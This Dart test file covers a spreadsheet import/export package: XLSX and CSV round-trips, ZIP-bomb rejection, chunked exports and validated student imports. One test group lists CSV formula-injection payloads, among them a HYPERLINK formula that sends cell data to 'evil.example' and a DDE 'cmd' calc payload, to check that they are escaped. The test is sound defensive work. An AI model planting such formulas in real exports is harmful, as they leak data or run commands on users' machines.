import 'dart:async';
import 'dart:convert';
import 'dart:io';
import 'dart:typed_data';

import 'package:daravel/daravel.dart';
import 'package:daravel_excel/daravel_excel.dart';
import 'package:daravel_excel/src/csv.dart';
import 'package:daravel_excel/src/zip.dart';
import 'package:test/test.dart';

import 'support/xls_builder.dart';

final class Student extends Model {
  static final ModelDefinition<Student> definition = ModelDefinition<Student>(
    table: 'students',
    factory: Student.new,
    fillable: ['nisn', 'name', 'email', 'score'],
  );

  @override
  ModelDefinition<Student> get modelDefinition => Student.definition;

  String get name => getAttr('name');
}

final class CreateStudents extends Migration {
  const CreateStudents();

  @override
  String get name => '2026_01_01_000000_create_students';

  @override
  Future<void> up(SchemaBuilder schema) => schema.create('students', (table) {
    table.id();
    table.string('nisn').unique();
    table.string('name');
    table.string('email').nullable();
    table.float('score').nullable();
    table.timestamps();
  });

  @override
  Future<void> down(SchemaBuilder schema) => schema.dropIfExists('students');
}

final class StudentsExport
    implements
        FromQuery,
        WithHeadings,
        WithMapping,
        WithTitle,
        WithColumnFormatting,
        WithCustomChunkSize {
  @override
  int get chunkSize => 3;

  @override
  Object query() => Student.definition.query().orderBy('nisn');

  @override
  List<Object?> headings() => ['NISN', 'Nama Lengkap', 'Nilai'];

  @override
  List<Object?> map(Object? row) {
    final student = row! as Student;
    return [
      student.getAttr<Object?>('nisn'),
      student.name.toUpperCase(),
      student.getAttr<Object?>('score'),
    ];
  }

  @override
  String title() => 'Siswa: 2026/27';

  @override
  Map<String, String> columnFormats() => {'C': NumberFormat.number00};
}

/// Nothing but a query.
final class PlainExport implements FromQuery {
  @override
  Object query() => Student.definition.query().orderBy('nisn');
}

/// Rows so wide that each fills a chunk of the CSV.
final class WideExport extends StudentsExport {
  @override
  List<Object?> map(Object? row) => ['x' * 70000];
}

final class ListExport implements FromCollection, WithHeadings {
  ListExport(this.rows, [this.heads = const []]);
  final List<Object?> rows;
  final List<Object?> heads;

  @override
  List<Object?> collection() => rows;

  @override
  List<Object?> headings() => heads;
}

final class _CustomCsvExport extends ListExport
    implements WithCustomCsvSettings {
  _CustomCsvExport(super.rows, this.settings);

  final CsvSettings settings;

  @override
  CsvSettings getCsvSettings() => settings;
}

/// [ListExport] with `CsvSettings(escapeFormulas: true)`.
final class EscapedListExport extends ListExport
    implements WithCustomCsvSettings {
  EscapedListExport(super.rows, [super.heads]);

  @override
  CsvSettings getCsvSettings() => const CsvSettings(escapeFormulas: true);
}

final class TwoSheets implements WithMultipleSheets {
  @override
  List<Object> sheets() => [
    _Titled(
      'Satu',
      ListExport([
        [1],
      ]),
    ),
    _Titled(
      'Dua',
      ListExport([
        ['a', 'b'],
      ]),
    ),
  ];
}

final class _Titled implements FromCollection, WithTitle {
  _Titled(this.name, this.inner);
  final String name;
  final ListExport inner;
  @override
  List<Object?> collection() => inner.rows;
  @override
  String title() => name;
}

final class StudentsImport
    with WithHeadingRow, SkipsEmptyRows
    implements ToModel, WithValidation, WithCustomValidationAttributes {
  @override
  Model? model(Map<String, Object?> row) => Student.definition.newInstance({
    'nisn': '${row['nisn']}',
    'name': row['nama_lengkap'],
    'email': row['email'],
    'score': row['nilai'],
  });

  @override
  Map<String, Object> rules() => {
    'nisn': 'required|unique:students,nisn',
    'nama_lengkap': 'required|string|max:20',
    'email': 'nullable|email',
    '*.nilai': 'nullable|numeric|between:0,100',
  };

  @override
  Map<String, String> customValidationAttributes() => {'nilai': 'score'};
}

final class LenientImport extends StudentsImport with SkipsFailures {}

final class BatchImport extends StudentsImport implements WithBatchInserts {
  @override
  int get batchSize => 2;
}

final class RowsImport implements OnEachRow, WithStartRow, WithLimit {
  final List<ExcelRow> rows = [];
  @override
  void onRow(ExcelRow row) => rows.add(row);
  @override
  int startRow() => 2;
  @override
  int limit() => 2;
}

final class ChunkedCollection
    with WithHeadingRow
    implements ToCollection, WithChunkReading {
  final List<int> sizes = [];
  @override
  int get chunkSize => 2;
  @override
  void collection(List<Map<String, Object?>> rows) => sizes.add(rows.length);
}

final class SecondSheet implements WithMultipleSheetImports {
  final RowsImport rows = RowsImport();
  @override
  Map<Object, Object> sheets() => {'Dua': rows};
}

/// Where the link at [path] points to; empty when it is gone by now.
String _target(String path) {
  try {
    return Link(path).targetSync();
  } on FileSystemException {
    return '';
  }
}

void main() {
  late Directory dir;
  late Application app;

  setUp(() async {
    dir = Directory.systemTemp.createTempSync('daravel_excel_');
    app = Application.configure(basePath: dir.path)
        .withEnv({
          'APP_ENV': 'testing',
          'LOG_LEVEL': 'error',
          'DB_DATABASE': '${dir.path}/app.sqlite',
        })
        .withMigrations(const [CreateStudents()])
        .withRouting(
          apiPrefix: '',
          api: (router) {
            router.get(
              '/students.xlsx',
              (_) => Excel.download(StudentsExport(), 'students.xlsx'),
            );
            router.post('/import', (Request request) async {
              await Excel.import(
                StudentsImport(),
                (await request.file('file'))!,
              );
              return {'ok': true};
            });
          },
        )
        .create();
    await app.boot();
    await app.run(() => App.make<Migrator>().run());
  });

  tearDown(() async {
    await app.shutdown();
    dir.deleteSync(recursive: true);
  });

  Future<void> seed(int n) => app.run(() async {
    for (var i = 1; i <= n; i++) {
      await Student.definition.query().create({
        'nisn': '00${100 + i}',
        'name': 'Siswa $i',
        'score': 70 + i + 0.5,
      });
    }
  });

  Future<List<List<Map<String, Object?>>>> read(
    List<int> bytes, {
    bool heading = false,
  }) => Excel.toArray(bytes, type: ExcelType.xlsx, headingRow: heading);

  group('XLSX writing and reading', () {
    test('every cell type round-trips', () async {
      final bytes = await Excel.raw(
        ListExport(
          [
            ['plain', 42, 3.25, true, false, null, DateTime.utc(2026, 10, 28)],
            [
              '  spaced  ',
              -7,
              1e-3,
              'a & b < c > "d"',
              'ünïcødé 🌴',
              '',
              DateTime.utc(2026, 10, 28, 7, 30),
            ],
            ['bad \u0000\u0001 chars', 9007199254740991],
          ],
          ['A', 'B'],
        ),
        ExcelType.xlsx,
      );
      final [rows] = await read(bytes);
      expect(rows[0], {'0': 'A', '1': 'B'});
      expect(rows[1].values.toList(), [
        'plain',
        42,
        3.25,
        true,
        false,
        null,
        46323,
      ]);
      expect(rows[2]['0'], '  spaced  ');
      expect(rows[2]['3'], 'a & b < c > "d"');
      expect(rows[2]['4'], 'ünïcødé 🌴');
      expect(
        ExcelDate.toDateTime(rows[2]['6']! as num),
        DateTime.utc(2026, 10, 28, 7, 30),
      );
      expect(rows[3]['0'], 'bad \u0001 chars');
      expect(rows[3]['1'], 9007199254740991);
    });

    test('sheets, titles and formats in the package parts', () async {
      final bytes = await Excel.raw(TwoSheets(), ExcelType.xlsx);
      final reader = await XlsxReader.open(RandomAccessSource.bytes(bytes));
      expect([for (final s in reader.sheets) s.name], ['Satu', 'Dua']);
      await reader.close();
      final dates = await Excel.raw(
        ListExport([
          [DateTime.utc(2026)],
        ]),
        ExcelType.xlsx,
      );
      final zip = await ZipReader.open(RandomAccessSource.bytes(dates));
      final styles = await utf8.decodeStream(zip.read('xl/styles.xml'));
      expect(styles, contains('formatCode="yyyy-mm-dd"'));
      final sheet = await utf8.decodeStream(
        zip.read('xl/worksheets/sheet1.xml'),
      );
      expect(sheet, contains('<c r="A1" s="1"><v>46023</v></c>'));
    });

    test('a ZIP bomb is refused, a non-ZIP is refused', () async {
      final big = await Excel.raw(
        ListExport([
          for (var i = 0; i < 2000; i++) ['x' * 100],
        ]),
        ExcelType.xlsx,
      );
      final zip = await ZipReader.open(RandomAccessSource.bytes(big));
      await expectLater(
        zip.read('xl/worksheets/sheet1.xml', maxBytes: 1000).drain<void>(),
        throwsA(isA<ZipFormatException>()),
      );
      await expectLater(
        Excel.toArray(
          utf8.encode('not a zip at all, sorry'),
          type: ExcelType.xlsx,
        ),
        throwsA(isA<ZipFormatException>()),
      );
    });
  });

  test(
    'shared strings are read up to the limit, whatever their path',
    () async {
      final base = await Excel.raw(
        ListExport([
          [1],
        ]),
        ExcelType.xlsx,
      );
      final zip = await ZipReader.open(RandomAccessSource.bytes(base));
      final writer = ZipStreamWriter.buffered();
      for (final name in zip.entries.keys) {
        final content = await utf8.decodeStream(zip.read(name));
        writer.entry(name)
          ..addString(
            name == 'xl/_rels/workbook.xml.rels'
                ? content.replaceFirst(
                    '<Relationship ',
                    '<Relationship Id="strings" Type="http://schemas.'
                        'openxmlformats.org/officeDocument/2006/relationships/'
                        'sharedStrings" Target="worksheets/strings.xml"/>'
                        '<Relationship ',
                  )
                : content,
          )
          ..close();
      }
      final strings = writer.entry('xl/worksheets/strings.xml')
        ..addString('<sst>');
      final megabyte = '<a b="${'x' * (4096 - 9)}"/>' * 256;
      for (var i = 0; i <= XlsxReader.maxPartBytes ~/ megabyte.length; i++) {
        strings.addString(megabyte);
      }
      strings
        ..addString('</sst>')
        ..close();
      writer.finish();
      await expectLater(
        XlsxReader.open(
          RandomAccessSource.bytes([for (final part in writer.take()) ...part]),
        ),
        throwsA(isA<ZipFormatException>()),
      );
    },
    timeout: const Timeout(Duration(minutes: 2)),
  );

  test('a damaged ZIP directory is a ZipFormatException', () async {
    final good = await Excel.raw(
      ListExport([
        [1],
      ]),
      ExcelType.xlsx,
    );
    // The end record is the last 22 bytes; it says where the directory is.
    final directory = ByteData.sublistView(
      good,
      good.length - 6,
    ).getUint32(0, Endian.little);

    // The name of the first entry runs past the end of the directory.
    final name = Uint8List.fromList(good)
      ..fillRange(directory + 28, directory + 30, 0xFF);
    await expectLater(
      ZipReader.open(RandomAccessSource.bytes(name)),
      throwsA(isA<ZipFormatException>()),
    );

    // The content of the first entry lies past the end of the file.
    final offset = Uint8List.fromList(good)
      ..fillRange(directory + 42, directory + 45, 0xFF);
    final zip = await ZipReader.open(RandomAccessSource.bytes(offset));
    await expectLater(
      zip.read(zip.entries.keys.first).drain<void>(),
      throwsA(isA<ZipFormatException>()),
    );
  });

  group('CSV', () {
    test('every field enclosed, as PhpSpreadsheet writes', () async {
      final bytes = await Excel.raw(
        ListExport(
          [
            ['a "q"', 'line\nbreak', 2.0, true, null, DateTime.utc(2026, 1, 2)],
          ],
          ['x', 'y'],
        ),
        ExcelType.csv,
      );
      expect(
        utf8.decode(bytes),
        '"x","y"\n"a ""q""","line\nbreak","2","TRUE","","2026-01-02"\n',
      );
    });

    test('empty rows, custom enclosures and unquoted fields', () async {
      const rows = [
        <Object?>[],
        [''],
        ['a::b', 'c', null],
      ];
      Future<String> write(String enclosure) async {
        final export = _CustomCsvExport(
          rows,
          CsvSettings(
            delimiter: '||',
            enclosure: enclosure,
            lineEnding: '\r\n',
          ),
        );
        return utf8.decode(await Excel.raw(export, ExcelType.csv));
      }

      expect(await write(''), '\r\n\r\na::b||c||\r\n');
      expect(await write('::'), '\r\n::::\r\n::a::::b::||::c::||::::\r\n');
    });

    test('flushes complete CSV rows after crossing the chunk size', () async {
      final large = 'x' * (64 * 1024 - 3);
      final chunks = await Excel.stream(
        ListExport([
          [large],
          ['a"b', '🍵'],
          ['last'],
        ]),
        ExcelType.csv,
      ).toList();
      expect(chunks.map(utf8.decode), ['"$large"\n"a""b","🍵"\n', '"last"\n']);
    });

    group('escapeFormulas (CWE-1236)', () {
      const hostile = [
        '=HYPERLINK("http://evil.example/?d="&A1,"open")',
        "=cmd|' /C calc'!A0",
        '+1+cmd|x',
        '-2+3+cmd|x',
        '@SUM(1+1)*cmd|x',
        '\t=1+1',
        '\r=1+1',
      ];

      test('text a spreadsheet would run gets a leading quote', () async {
        final bytes = await Excel.raw(
          EscapedListExport([
            for (final text in hostile) [text],
          ]),
          ExcelType.csv,
        );
        final rows = await parseCsv(
          Stream.value(bytes),
          const CsvSettings(),
        ).toList();
        expect(
          [for (final row in rows) row.single],
          [for (final text in hostile) "'$text"],
        );
      });

      test('numbers, dates, booleans and plain text are unchanged', () async {
        final bytes = await Excel.raw(
          EscapedListExport([
            [-5, 2.5, '-5', '+6281234567', '1.5e3', 'Ana', 'a=b', true],
            [DateTime.utc(2026, 1, 2), null, '', '- item', 'x@y.z', '=', 0],
          ]),
          ExcelType.csv,
        );
        expect(
          utf8.decode(bytes),
          '"-5","2.5","-5","+6281234567","1.5e3","Ana","a=b","TRUE"\n'
          '"2026-01-02","","","\'- item","x@y.z","\'=","0"\n',
        );
      });

      test('off by default, as in Laravel Excel', () async {
        final bytes = await Excel.raw(
          ListExport([
            ['=1+1', '@x'],
          ]),
          ExcelType.csv,
        );
        expect(utf8.decode(bytes), '"=1+1","@x"\n');
      });

      test('escapeCsvFormula on its own', () {
        expect(escapeCsvFormula('=1+1'), "'=1+1");
        expect(escapeCsvFormula('-12.5'), '-12.5');
        expect(escapeCsvFormula('-'), "'-");
        expect(escapeCsvFormula(''), '');
        expect(escapeCsvFormula('Budi'), 'Budi');
      });
    });

    test('reading: quotes, CRLF, BOM, detected delimiters, numbers', () async {
      Future<List<List<String>>> parse(
        String text, [
        CsvSettings settings = const CsvSettings(),
      ]) => parseCsv(Stream.value(utf8.encode(text)), settings).toList();
      expect(await parse('﻿a,"b ""c""",\r\n"d\ne",f'), [
        ['a', 'b "c"', ''],
        ['d\ne', 'f'],
      ]);
      expect(await parse('a;b;c\n1;2;3'), [
        ['a', 'b', 'c'],
        ['1', '2', '3'],
      ]);
      final [rows] = await Excel.toArray(
        utf8.encode('nisn,nilai,aktif\n0123,42,TRUE\n9,4.5,false\n+7,5.,yes\n'),
        type: ExcelType.csv,
        headingRow: true,
      );
      expect(rows, [
        {'nisn': '0123', 'nilai': 42, 'aktif': true},
        {'nisn': 9, 'nilai': 4.5, 'aktif': false},
        {'nisn': 7, 'nilai': 5.0, 'aktif': 'yes'},
      ]);
    });
  });

  group('exports', () {
    test('a query read in chunks, mapped, formatted', () async {
      await seed(7);
      final bytes = await app.run(
        () => Excel.raw(StudentsExport(), ExcelType.xlsx),
      );
      final reader = await XlsxReader.open(RandomAccessSource.bytes(bytes));
      expect(reader.sheets.single.name, 'Siswa 202627');
      final rows = await reader.rows(reader.sheets.single).toList();
      await reader.close();
      expect(rows.first.cells, ['NISN', 'Nama Lengkap', 'Nilai']);
      expect(rows, hasLength(8));
      expect(rows[1].cells, ['00101', 'SISWA 1', 71.5]);
      expect(rows.last.number, 8);
    });

    test(
      'download streams with the right headers; store writes a disk',
      () async {
        await seed(3);
        final response = await app.handle(Request.fake(path: '/students.xlsx'));
        expect(response.status, 200);
        expect(
          response.headers.first('content-type'),
          startsWith(
            'application/vnd.openxmlformats-officedocument.spreadsheetml.sheet',
          ),
        );
        expect(
          response.headers.first('content-disposition'),
          contains('filename="students.xlsx"'),
        );
        final body = await response.bodyBytes();
        expect(body.sublist(0, 2), [0x50, 0x4b]);
        expect((await read(body)).single, hasLength(4));

        await app.run(() async {
          final disk = Storage.fake('reports');
          await Excel.store(
            StudentsExport(),
            'out/students.csv',
            disk: 'reports',
          );
          final csv = await disk.get('out/students.csv');
          expect(csv.split('\n').first, '"NISN","Nama Lengkap","Nilai"');
        });
      },
    );
  });

  group('a cancelled export', () {
    late List<String> queries;

    Future<void> run(Future<void> Function() body) async {
      await seed(12);
      await app.run(() async {
        queries = [];
        DB.listen((query) {
          if (query.sql.contains('students')) {
            queries.add(query.sql);
          }
        });
        await body().timeout(const Duration(seconds: 10));
        final asked = queries.length;
        await Future<void>.delayed(const Duration(milliseconds: 100));
        expect(queries, hasLength(asked), reason: 'no query after cancel()');
        expect(asked, lessThanOrEqualTo(2), reason: 'of five');
      });
    }

    for (final type in [ExcelType.csv, ExcelType.xlsx]) {
      test('${type.label}: asks for no further rows', () async {
        await run(() async {
          // On the first query: SQLite answers so fast that a timer only
          // fires once the export is done.
          final cancelled = Completer<void>();
          late final StreamSubscription<List<int>> subscription;
          DB.listen((query) {
            if (!cancelled.isCompleted && queries.isNotEmpty) {
              cancelled.complete(subscription.cancel());
            }
          });
          subscription = Excel.stream(StudentsExport(), type).listen((_) {});
          await cancelled.future;
        });
      });
    }

    test('asks for nothing when it is cancelled at once', () async {
      await run(() async {
        // Without headings: the query is the first thing it asks for.
        await Excel.stream(
          PlainExport(),
          ExcelType.csv,
        ).listen((_) {}).cancel();
        expect(queries, isEmpty);
      });
    });

    test('ends while its reader is paused', () async {
      await run(() async {
        final chunks = StreamIterator(
          Excel.stream(WideExport(), ExcelType.csv),
        );
        expect(await chunks.moveNext(), isTrue);
        await Future<void>.delayed(const Duration(milliseconds: 50));
        await chunks.cancel();
      });
    });
  });

  group('imports', () {
    List<int> sheet(List<List<Object?>> rows) => _xlsx(rows);

    test('rows become models, keyed by slugged headings', () async {
      await app.run(() async {
        await Excel.import(
          StudentsImport(),
          sheet([
            ['NISN', 'Nama Lengkap', 'Email', 'Nilai'],
            ['111', 'Ana', 'ana@x.test', 90],
            [null, null, null, null],
            ['222', 'Bo', null, 75.5],
          ]),
          type: ExcelType.xlsx,
        );
        final all = await Student.definition.query().orderBy('nisn').get();
        expect([for (final s in all) s.name], ['Ana', 'Bo']);
        expect(all.last.getAttr<Object?>('score'), 75.5);
      });
    });

    test(
      'an .xls upload is imported as an .xlsx one, by its content',
      () async {
        final xls = xlsFile([
          (
            'Siswa',
            0,
            [
              label(0, 0, 'NISN'),
              label(0, 1, 'Nama Lengkap'),
              label(0, 2, 'Email'),
              label(0, 3, 'Nilai'),
              label(1, 0, '111'),
              label(1, 1, 'Ana'),
              number(1, 3, 90),
              label(2, 0, '222'),
              label(2, 1, 'Bo'),
              number(2, 3, 75.5),
            ],
          ),
        ]);
        await app.run(() async {
          await Excel.import(
            StudentsImport(),
            // A name that says otherwise: the content decides.
            UploadedFile.fromBytes(xls, name: 'students.xlsx'),
          );
          final all = await Student.definition.query().orderBy('nisn').get();
          expect([for (final s in all) s.name], ['Ana', 'Bo']);
          expect(all.last.getAttr<Object?>('score'), 75.5);
        });
      },
    );

    test('failures name the sheet row; nothing is saved', () async {
      final file = sheet([
        ['NISN', 'Nama Lengkap', 'Email', 'Nilai'],
        ['111', 'Ana', 'ana@x.test', 90],
        ['222', 'B' * 30, 'not-an-email', 101],
        [null, 'Cy', null, null],
      ]);
      await app.run(() async {
        try {
          await Excel.import(StudentsImport(), file, type: ExcelType.xlsx);
          fail('expected a validation exception');
        } on ExcelValidationException catch (e) {
          expect(
            {for (final f in e.failures) '${f.row}.${f.attribute}'},
            {'3.nama_lengkap', '3.email', '3.nilai', '4.nisn'},
          );
          final score = e.failures.firstWhere((f) => f.attribute == 'nilai');
          expect(
            score.errors.single,
            'The score field must be between 0 and 100.',
          );
          expect(score.values['nisn'], '222');
          expect(
            score.toList().single,
            startsWith('There was an error on row 3. '),
          );
          expect(e.status, 422);
        }
        expect(
          await Student.definition.query().count(),
          0,
          reason: 'rolled back',
        );
      });

      final response = await app.handle(
        Request.fake(
          method: 'POST',
          path: '/import',
          files: {'file': UploadedFile.fromBytes(file, name: 'students.xlsx')},
        ),
      );
      expect(response.status, 422);
      final body =
          jsonDecode(await response.bodyText()) as Map<String, Object?>;
      expect((body['errors']! as Map).keys, contains('3.email'));
    });

    test('SkipsFailures keeps the valid rows and the failures', () async {
      await app.run(() async {
        final import = LenientImport();
        await Excel.import(
          import,
          sheet([
            ['NISN', 'Nama Lengkap'],
            ['111', 'Ana'],
            ['222', null],
            ['333', 'Cy'],
          ]),
          type: ExcelType.xlsx,
        );
        expect([for (final f in import.failures()) f.row], [3]);
        expect(await Student.definition.query().count(), 2);
      });
    });

    test('batch inserts, chunks, start rows, limits, sheets by name', () async {
      await app.run(() async {
        await Excel.import(
          BatchImport(),
          sheet([
            ['NISN', 'Nama Lengkap'],
            for (var i = 1; i <= 5; i++) ['$i', 'S$i'],
          ]),
          type: ExcelType.xlsx,
        );
        expect(await Student.definition.query().count(), 5);

        final chunked = ChunkedCollection();
        await Excel.import(
          chunked,
          utf8.encode('a,b\n1,2\n3,4\n5,6\n'),
          type: ExcelType.csv,
        );
        expect(chunked.sizes, [2, 1]);

        final two = await Excel.raw(TwoSheets(), ExcelType.xlsx);
        final rows = RowsImport();
        await Excel.import(
          rows,
          sheet([
            ['h'],
            ['r2'],
            ['r3'],
            ['r4'],
          ]),
          type: ExcelType.xlsx,
        );
        expect([for (final r in rows.rows) r.index], [2, 3]);
        expect(rows.rows.first['0'], 'r2');

        final second = SecondSheet();
        await Excel.import(second, two, type: ExcelType.xlsx);
        expect(
          second.rows.rows,
          isEmpty,
          reason: 'Dua has one row, before startRow 2',
        );
      });
    });

    test('a file that a disk cannot read leaves nothing behind', () async {
      final temp = Directory('${dir.path}/temp')..createSync();
      await app.run(() async {
        Storage.fake('uploads');
        await IOOverrides.runZoned(
          () => expectLater(
            Excel.import(StudentsImport(), 'missing.csv', disk: 'uploads'),
            throwsA(anything),
          ),
          getSystemTempDirectory: () => temp,
        );
      });
      expect(temp.listSync(), isEmpty);
      if (Platform.isLinux) {
        expect(
          [
            // Without what is behind the links: another suite of this process
            // may close it meanwhile.
            for (final fd in Directory(
              '/proc/self/fd',
            ).listSync(followLinks: false))
              _target(fd.path),
          ].where((path) => path.startsWith(temp.path)),
          isEmpty,
          reason: 'no file is left open',
        );
      }
    });

    test('a file on a disk, an upload kept on disk', () async {
      await app.run(() async {
        final disk = Storage.fake('uploads');
        await disk.put('in/students.csv', 'NISN,Nama Lengkap\n555,Eko\n');
        await Excel.import(
          StudentsImport(),
          'in/students.csv',
          disk: 'uploads',
        );
        final path = '${dir.path}/upload.xlsx';
        File(path).writeAsBytesSync(
          sheet([
            ['NISN', 'Nama Lengkap'],
            ['666', 'Fa'],
          ]),
        );
        await Excel.import(
          StudentsImport(),
          UploadedFile.temporary(
            path: path,
            clientName: 'upload.xlsx',
            clientMimeType: 'application/octet-stream',
            size: File(path).lengthSync(),
            header: const [],
          ),
        );
        expect(await Student.definition.query().count(), 2);
      });
    });
  });

  test('Excel dates and column letters', () {
    expect(ExcelDate.fromDateTime(DateTime.utc(1900, 1, 1)), 1);
    expect(ExcelDate.fromDateTime(DateTime.utc(1900, 3, 1)), 61);
    expect(ExcelDate.toDateTime(45658.5), DateTime.utc(2025, 1, 1, 12));
    expect(
      [
        for (final i in [0, 25, 26, 701, 702]) columnLetter(i),
      ],
      ['A', 'Z', 'AA', 'ZZ', 'AAA'],
    );
    expect(columnIndex('aaa'), 702);
  });

  test(
    'a text or a title that is too long is not cut inside an emoji',
    () async {
      final writer = XlsxWriter()
        ..startSheet('😀' * 20)
        ..addRow(['${'a' * 32766}😀'])
        ..startSheet('😀' * 20);
      writer.finish();
      final reader = await XlsxReader.open(
        RandomAccessSource.bytes([for (final chunk in writer.take()) ...chunk]),
      );
      expect(
        [for (final sheet in reader.sheets) sheet.name],
        ['😀' * 15, '${'😀' * 14} 1'],
      );
      final rows = await reader.rows(reader.sheets.first).toList();
      expect(rows.single.cells.single, 'a' * 32766);
      await reader.close();
    },
  );

  test('control characters that Excel escaped are read as such', () async {
    // PhpSpreadsheet leaves the text of a formula (`t="str"`) as it is.
    const text = 'a_x000B_b_x001F_c_x0009__x000D__x0041__x000b__x0000_';
    const read = 'a\x0Bb\x1Fc_x0009__x000D__x0041__x000b__x0000_';
    final zip = ZipStreamWriter.buffered();
    void part(String name, String xml) => zip.entry(name)
      ..addString(xml)
      ..close();
    part(
      'xl/workbook.xml',
      '<workbook><sheets><sheet name="S" r:id="a"/></sheets></workbook>',
    );
    part(
      'xl/_rels/workbook.xml.rels',
      '<Relationships>'
          '<Relationship Id="a" Type="x/worksheet" Target="worksheets/a.xml"/>'
          '<Relationship Id="b" Type="x/sharedStrings" Target="s.xml"/>'
          '</Relationships>',
    );
    part('xl/s.xml', '<sst><si><t>$text</t></si></sst>');
    part(
      'xl/worksheets/a.xml',
      '<worksheet><sheetData><row><c t="s"><v>0</v></c>'
          '<c t="inlineStr"><is><t>$text</t></is></c>'
          '<c t="str"><v>$text</v></c></row></sheetData></worksheet>',
    );
    zip.finish();
    final reader = await XlsxReader.open(
      RandomAccessSource.bytes([for (final chunk in zip.take()) ...chunk]),
    );
    final rows = await reader.rows(reader.sheets.single).toList();
    expect(rows.single.cells, [read, read, text]);
    await reader.close();
  });

  test('control characters are written as Excel escapes them', () async {
    Future<List<Object?>> readBack(List<int> bytes) async {
      final reader = await XlsxReader.open(RandomAccessSource.bytes(bytes));
      final rows = await reader.rows(reader.sheets.first).toList();
      await reader.close();
      return rows.single.cells;
    }

    // Text that only looks like an escape is told from one (`_x005F_`), also
    // where the escape of a character after it would complete it.
    const texts = [
      'a\x01b\x0B\x1F',
      'tab\there',
      '_x0001_',
      '_x0041_x000B_ _x00_',
      '_x0001\x02',
      '_x005F_',
      '_x005F_x0001_',
    ];
    final bytes = _xlsx([texts]);
    expect(await readBack(bytes), texts);
    // What nothing can hold is left out, before the text is looked at.
    expect(
      await readBack(
        _xlsx([
          ['a\x00b\uFFFE', '_x0001\x00_'],
        ]),
      ),
      ['ab', '_x0001_'],
    );

    final zip = await ZipReader.open(RandomAccessSource.bytes(bytes));
    final sheet = await utf8.decodeStream(zip.read('xl/worksheets/sheet1.xml'));
    expect(sheet, contains('>a_x0001_b_x000B__x001F_<'));
    expect(sheet, contains('>_x005F_x0001_<'));
    expect(sheet, contains('>_x005F_x0001_x0002_<'));
    await zip.close();
  });
}

/// An XLSX of [rows] written by the package (the interop script checks
/// files from Laravel Excel).
List<int> _xlsx(List<List<Object?>> rows) {
  final writer = XlsxWriter()..startSheet('Sheet1');
  for (final row in rows) {
    writer.addRow(row);
  }
  writer.finish();
  final builder = BytesBuilder();
  for (final chunk in writer.take()) {
    builder.add(chunk);
  }
  return builder.takeBytes();
}
